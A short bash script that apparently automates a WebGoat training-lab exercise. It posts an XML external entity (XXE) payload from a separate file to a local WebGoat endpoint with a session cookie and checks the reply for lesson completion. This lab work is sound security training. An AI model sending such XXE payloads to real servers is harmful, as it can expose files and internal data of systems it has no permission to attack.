#!/usr/bin/env bash
set -euo pipefail
BASE="${BASE:-http://127.0.0.1:8080}"
: "${WEBGOAT_COOKIE:?set WEBGOAT_COOKIE to the authenticated WebGoat cookie}"
DIR="$(dirname "$0")"
curl -sS -X POST "$BASE/WebGoat/xxe/simple" \
  -H "Cookie: $WEBGOAT_COOKIE" \
  -H "Content-Type: application/xml" \
  --data-binary "@$DIR/payload.xml" | tee "$DIR/simple-response.json"
grep -q '"lessonCompleted" : true' "$DIR/simple-response.json"
